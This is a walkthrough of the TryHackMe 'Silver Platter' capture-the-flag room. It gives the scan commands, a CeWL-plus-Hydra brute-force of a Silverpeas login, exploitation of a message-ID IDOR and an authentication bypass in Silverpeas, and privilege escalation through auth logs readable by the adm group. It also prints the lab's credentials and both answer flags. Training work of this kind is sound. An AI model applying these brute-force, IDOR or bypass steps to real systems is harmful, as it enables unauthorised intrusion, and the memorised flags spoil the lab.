# Silver Platter

![23 Silver Platter](../assets/silver-platter.jpg)

- **Room:** https://tryhackme.com/room/silverplatter
- **Difficulty:** Medium
- **Type:** Free boot-to-root / CTF challenge room — not a guided tutorial
- **Creator:** Tyler Ramsbey
- **Official description:** "Can you breach the server?"
- **Official welcome text:** "Think you've got what it takes to outsmart the Hack Smarter Security team? They claim to be unbeatable, and now it's your chance to prove them wrong. Dive into their web server, find the hidden flags, and show the world your elite hacking skills… Hack Smarter Security has fortified the server against common attacks and their password policy requires passwords that have not been breached (they check it against the rockyou.txt — that's how 'cool' they are)… **Make sure you wait a full 5 minutes after you start the machine before scanning or doing any enumeration.**"

> Note on difficulty: the two most recent walkthroughs list this room as Medium; one older writeup calls it Easy. Medium is used here as the better-supported value.

## Learning objectives

- Web enumeration and OSINT from a public site (finding a username in a Contact page)
- Targeted/custom wordlist generation with CeWL when a generic wordlist (rockyou.txt) is explicitly blocked by password policy
- Password brute-forcing a web login with Hydra / Burp Suite Intruder
- IDOR / broken access control — enumerating Silverpeas message IDs (`ReadMessage.jsp?ID=`) to read another user's message (CVE-2023-47323)
- SSH access and Linux privilege escalation via group membership (`adm` → readable `/var/log/`)
- Credential exposure in logs and password reuse (PostgreSQL password passed via `docker run -e` logged in `auth.log.2`, reused as `tyler`'s system password)
- Least-privilege failure: unrestricted `sudo (ALL : ALL) ALL` for `tyler`

## Tools used

Nmap / RustScan, dirsearch / feroxbuster / Gobuster, CeWL, Hydra, Burp Suite (Intruder/Repeater), SSH, LinPEAS (optional enumeration), `grep` / `find` / `sudo`

## Diagrams

### The attack chain — each finding unlocks the next step

```mermaid
flowchart LR
    A[Nmap\n22, 80, 8080] --> B[Contact page\nusername: scr1ptkiddy]
    B --> C[CeWL wordlist\n+ Hydra\nSilverpeas login]
    C --> D[IDOR\nReadMessage.jsp?ID=6\nSSH creds for tim]
    D --> E[SSH as tim\nuser flag]
    E --> F[adm group\n/var/log/auth.log.2\ntyler's password]
    F --> G[su tyler\nsudo su\nroot flag]
```

*Diagram: enumeration chains the findings — no single exploit, each step selects the next tool. Diagram created for this writeup.*

### Where the secrets leaked

```mermaid
flowchart TD
    A[rockyou.txt blocked\nby password policy] --> B[Site-derived wordlist\nCeWL → adipiscing]
    C[IDOR: no ownership\ncheck on message ID] --> D[SSH creds in\nanother user's message]
    E[Password on the\ncommand line] --> F[Logged in auth.log.2\n+ reused as system password]
    G[Unrestricted sudo\nALL : ALL] --> H[Root]
```

*Diagram: three separate design failures — a blocked wordlist, an unchecked ID, and a secret on the command line — each handed over the next credential. Diagram created for this writeup.*

## Methodology

### 1. Reconnaissance

Wait a full 5 minutes after starting the machine before scanning. Then enumerate services (use your own assigned IP):

```bash
nmap -sS -sV <TARGET-IP>
# or
rustscan -a <TARGET-IP> -r 1-65535 --ulimit 5000 -- -Pn -sC -sV
```

Open ports found:

| Port | Service |
|------|---------|
| 22/tcp | SSH — OpenSSH 8.9p1 Ubuntu |
| 80/tcp | HTTP — nginx 1.18.0, "Hack Smarter Security" corporate site |
| 8080/tcp | HTTP-proxy — 404 on root |

### 2. Web enumeration (port 80)

Browse the site; directory scans (`feroxbuster` / `dirsearch` / `gobuster`) find only static assets. The **Contact** section is the key find: it names the project manager's username **`scr1ptkiddy`** on a platform called **Silverpeas**.

### 3. Find Silverpeas (port 8080)

Directory brute-forcing on 8080 finds `/console/` (404) and `/website/` (403) — dead ends. Trying the platform name directly works:

```
http://<TARGET-IP>:8080/silverpeas
```

→ Silverpeas login portal. (Default credentials `SilverAdmin` / `SilverAdmin` do **not** work.)

### 4. Targeted wordlist + brute force (foothold)

The room states passwords are checked against rockyou.txt, so rockyou is useless by design. Build a wordlist from the site itself:

```bash
cewl http://<TARGET-IP>/ > pass.txt
```

Capture the login POST (`POST /silverpeas/AuthenticationServlet`, `Login=scr1ptkiddy&Password=…&DomainId=0`; failure redirects to `defaultLogin.jsp`), then brute-force:

```bash
hydra -l scr1ptkiddy -P pass.txt <TARGET-IP> -s 8080 http-post-form \
  "/silverpeas/AuthenticationServlet:Login=^USER^&Password=^PASS^&DomainId=0:F=defaultLogin.jsp" -vV
```

**Answer — credentials: `scr1ptkiddy` / `adipiscing`** — a lorem-ipsum word from the homepage.

> Alternative foothold (not the intended path): Silverpeas auth bypass **CVE-2024-36042** — removing the `Password` parameter from the `AuthenticationServlet` request in Burp Suite logs in as any user without a password.

### 5. IDOR in Silverpeas messages → SSH credentials

Logged in as `scr1ptkiddy`, messages are read via:

```
http://<TARGET-IP>:8080/silverpeas/RSILVERMAIL/jsp/ReadMessage.jsp?ID=<n>
```

The `ID` parameter has no ownership check (CVE-2023-47323). Incrementing IDs: **ID=6** contains SSH credentials:

- Username: `tim`
- Password: `cm0nt!md0ntf0rg3tth!spa$$w0rdagainlol`

### 6. SSH + user flag

```bash
ssh tim@<TARGET-IP>
# Password: cm0nt!md0ntf0rg3tth!spa$$w0rdagainlol
cat user.txt
```

**Answer — user flag: `THM{c4ca4238a0b923820dcc509a6f75849b}`** (found in `/home/tim/user.txt`)

`sudo -l` shows `tim` has no sudo rights.

### 7. Privilege escalation via the `adm` group and auth logs

```bash
id
# uid=1001(tim) gid=1001(tim) groups=1001(tim),4(adm)
```

Membership in `adm` allows reading `/var/log/`. Search the rotated auth log:

```bash
grep -iR tyler /var/log/
# or: grep -r "sudo\|password" /var/log/auth.log* 2>/dev/null
```

In **`/var/log/auth.log.2`**: `tyler` ran `sudo docker run --name postgresql -d -e POSTGRES_PASSWORD=_Zd_zx7N823/` — the password was passed on the command line and logged. It is reused as `tyler`'s system password:

```bash
su tyler
# Password: _Zd_zx7N823/
sudo -l
# (ALL : ALL) ALL
sudo su
cat /root/root.txt
```

**Answer — root flag: `THM{098f6bcd4621d373cade4e832627b4f6}`** (found in `/root/root.txt`)

## All Questions & Answers

| # | Question | Answer |
|---|----------|--------|
| 1 | What is the user flag? | `THM{c4ca4238a0b923820dcc509a6f75849b}` |
| 2 | What is the root flag? | `THM{098f6bcd4621d373cade4e832627b4f6}` |

The room has exactly one task — "Welcome to Silver Platter" — with these two questions.

## Key takeaways

- Generic wordlists fail by design here; site-derived words (CeWL) are the intended crack for `adipiscing`.
- Never trust a client-supplied ID without an ownership check — IDOR in message IDs handed over SSH credentials.
- Secrets on the command line end up in logs (`sudo` audit logs, shell history, `ps`); use Docker secrets / `--env-file`, never `-e` with a plaintext password.
- Password reuse turns a leaked service password into a full account compromise; unrestricted sudo (`ALL:ALL`) is equivalent to permanent root.
- Group membership is a privilege-escalation vector: `adm` membership meant read access to `/var/log/`, and the logs held the next credential.

## Sources

- Official room: https://tryhackme.com/room/silverplatter
